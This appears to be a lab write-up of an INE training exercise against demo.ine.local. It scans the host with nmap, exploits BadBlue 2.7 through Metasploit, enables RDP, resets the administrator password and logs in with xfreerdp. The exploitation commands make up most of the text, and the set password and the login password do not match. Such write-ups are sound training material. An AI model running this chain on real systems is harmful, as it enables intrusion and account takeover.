# Windows: Enabling Remote Desktop

## Lab Environment

In this lab environment, you will be provided with GUI access to a Kali machine. The target machine running a vulnerable application will be accessible at **demo.ine.local**.

Your task is to fingerprint the vulnerable application using the tools available on the Kali machine and then exploit the vulnerability using the Metasploit framework. Then, enable the target machine RDP service and access it using xfreerdp tool.

**Objective:** Your task is to find and exploit the vulnerable application and get the RDP session to find the flag!

**Note:** rdesktop will not work on this setup as it does not support NLA. Please use xfreerdp to connect to the RDP server.

## Tools

The best tools for this lab are:

* Nmap
* Metasploit Framework
* xfreerdp

## Writeup

```sh
nmap -sSVC demo.ine.local

PORT      STATE SERVICE      VERSION
80/tcp    open  http         BadBlue httpd 2.7
135/tcp   open  msrpc        Microsoft Windows RPC
139/tcp   open  netbios-ssn  Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds Microsoft Windows Server 2008 R2 - 2012 microsoft-ds
49152/tcp open  msrpc        Microsoft Windows RPC
49153/tcp open  msrpc        Microsoft Windows RPC
49154/tcp open  msrpc        Microsoft Windows RPC
49155/tcp open  msrpc        Microsoft Windows RPC
49165/tcp open  msrpc        Microsoft Windows RPC
Service Info: OSs: Windows, Windows Server 2008 R2 - 2012; CPE: cpe:/o:microsoft:windows

Host script results:
| smb-security-mode: 
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
| smb2-security-mode: 
|   3:0:2: 
|_    Message signing enabled but not required
| smb2-time: 
|   date: 2025-06-10T18:08:35
|_  start_date: 2025-06-10T18:06:00

```

```sh
msfconsole
use exploit/windows/http/badblue_passthru
set RHOSTS demo.ine.local
exploit
```

<figure><img src="../../../../.gitbook/assets/image (40).png" alt=""><figcaption></figcaption></figure>

```sh
background
use post/windows/manage/enable_rdp
set session 1
run
```

<figure><img src="../../../../.gitbook/assets/image (41).png" alt=""><figcaption></figcaption></figure>

```sh
sessions -i 1
shell
net user administrator cibaism_o5
```

<figure><img src="../../../../.gitbook/assets/image (43).png" alt=""><figcaption></figcaption></figure>

```sh
xfreerdp /u:administrator /p:cibaism_05 /v:demo.ine.local
```

<figure><img src="../../../../.gitbook/assets/image (44).png" alt=""><figcaption></figcaption></figure>
